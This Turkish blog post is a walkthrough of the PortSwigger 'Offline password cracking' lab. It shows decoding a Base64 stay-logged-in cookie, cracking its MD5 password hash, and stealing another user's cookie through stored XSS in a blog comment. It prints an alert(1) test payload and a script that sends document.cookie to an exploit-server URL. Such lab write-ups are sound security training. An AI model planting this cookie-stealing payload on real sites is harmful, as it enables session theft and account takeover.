---
title: "PortSwigger “Offline password cracking” Lab — Çözüm & Walkthrough"
summary: "Authentication zafiyeti nedir? Authentication web güvenliğinin temellerindendir. Ancak brute-force’a karşı zayıf koruma ya da hatalı mantık doğrulamanın atlatmasına yol açabilir. Bu da sıradan hesaplardan yönetici…"
publishedAt: "2025-09-25"
author: "Mirac Kayikci"
icon: "crack"
topic: "security"
tags: ["portswigger", "web-security", "walkthrough", "password-cracking", "authentication"]
---

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/01.webp)

### Authentication zafiyeti nedir?

Authentication web güvenliğinin temellerindendir. Ancak brute-force’a karşı zayıf koruma ya da hatalı mantık doğrulamanın atlatmasına yol açabilir. Bu da sıradan hesaplardan yönetici hesaplarına kadar tüm sistemin riske girmesi demektir.

### PortSwigger Web Security Academy üzerinden laboratuvarımızı incelemeye başlayalım.

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/02.webp)

Bu lab kullanıcının password hash’ini cookie’de saklıyor. Lab’da post bölümlerinde bir **XSS** zafiyeti bulunuyor. Labı çözmek için Carlos’un cookie’sini **(stay-logged-in cookie)** ele geçirip parolasını kır. Ardından **carlos** olarak giriş yap ve “**My account**” sayfasından hesabını sil.

Giriş bilgileri: **wiener:peter**  
Hedefin kullanıcı adı: **carlos**

Lab’a başlamak için önce **ACCESS THE LAB** butonuna basıyoruz.

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/03.webp)

My account’a tıklayıp login sayfasına yönlendiriliyoruz.

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/04.webp)

My account’a tıklayıp login sayfasına gidiyoruz. Verilen **username** ve **password** alanlarını dolduruyoruz. “Stay logged in” kutusunu işaretleyip **stay-logged-in cookie**’nin oluşturulmasını sağlıyoruz. Ancak **Log in**’e basmadan önce **Burp Suite**’i başlatıp proxy ile istekleri yakalamalıyız. Şimdi giriş yapıp istekleri inceleyelim.

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/05.webp)

POST /login isteğinin response’unda **stay-logged-in cookie** set edildi, içindeki token **Base64** ile encode edilmiş. Önce **Decoder** ile decode edip içeriğe bakalım

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/06.webp)

wiener kullanıcı adına karşılık bir MD5 hash geldi, şimdi bu hash’i kıralım.

Hash’i kırmak için farklı araçlarkullanılabilir; ben online cracker **CrackStation** (<https://crackstation.net/>) kullanacağım.

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/07.webp)

Result kısmında gördüğümüz Wiener hesabının (aktif oturumumuzun) parolası çıktı. Bu, **stay-logged-in cookie**’lerin içinde **username** ve **password** bulunduğunu gösteriyor. Hedefimiz **carlos**’un cookie’sini elde etmek; bunun için **XSS** kullanacağız. Şimdi blog sayfasının **Home** bölümüne gidip **View post** ile random bir post açalım.

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/08.webp)![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/09.webp)

Postun **comment** kısmına gelip basit bir “***<script>alert(1)</script>”*** **payload** ile XSS testi yapıyoruz. **Name**, **email** ve **website** alanlarını rastgele doldurabilirsiniz.

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/10.webp)

Payload’ı eklediğimiz postu açtığımızda, script’in çalıştığını ve page source’a yansıdığını göreceğiz. Test aşamasında XSS’in doğrulandığını söyleyebiliriz. Bir sonraki adımda cookie exfiltration işlemine geçebiliriz.

Öncelikle **“Go to exploit server”** seçeneğine tıklayıp Exploit Server’ı açalım.

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/11.webp)

Exploit server URL’imizi kopyalayalım; bu URL’yi **document.location** olarak kullanarak cookie'yi exploit server'ımıza exfiltrate edip görüntüleyeceğiz.

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/12.webp)

Comment kısmına “***<script>document.location=”YOUR-EXPLOİT-SERVER-URL”+document.cookie</script>”*** payloadını yazıp gönderelim ve ardından geri exploit servere dönüp **Access log a** basarak loglarımızı inceleyelim

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/13.webp)![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/14.webp)

Burada 10.\* aralığındaki bir IP’den gelen istekte stay-logged-in cookie'sini yakaladığımızı görüyoruz.

Şimdi bu **base64**'ü decode edelim, ardından çıkacak MD5'i kıralım.

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/15.webp)![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/16.webp)

Elde ettiğimiz **“onceuponatime”** parolasıyla **carlos** hesabına giriş yapalım.

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/17.webp)

Carlos hesabına giriş yaptık. Şimdi sırayla **“My account”** bölümüne gidip **“Delete account”**’a tıklayalım; **“Are you sure?”** sayfasında Carlos’un parolasını girip hesabı silelim.

![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/18.webp)![](/blog/portswigger-offline-password-cracking-lab-cozum-walkthrough/19.webp)

Kullanıcıyı sildikten sonra **‘Congratulations, you solved the lab!’** yazısını görüyoruz ve lab başarıyla çözüldü.

Bu uygulama ile birlikte **Offline password cracking** senaryosunu pratikte test etmiş olduk.

---
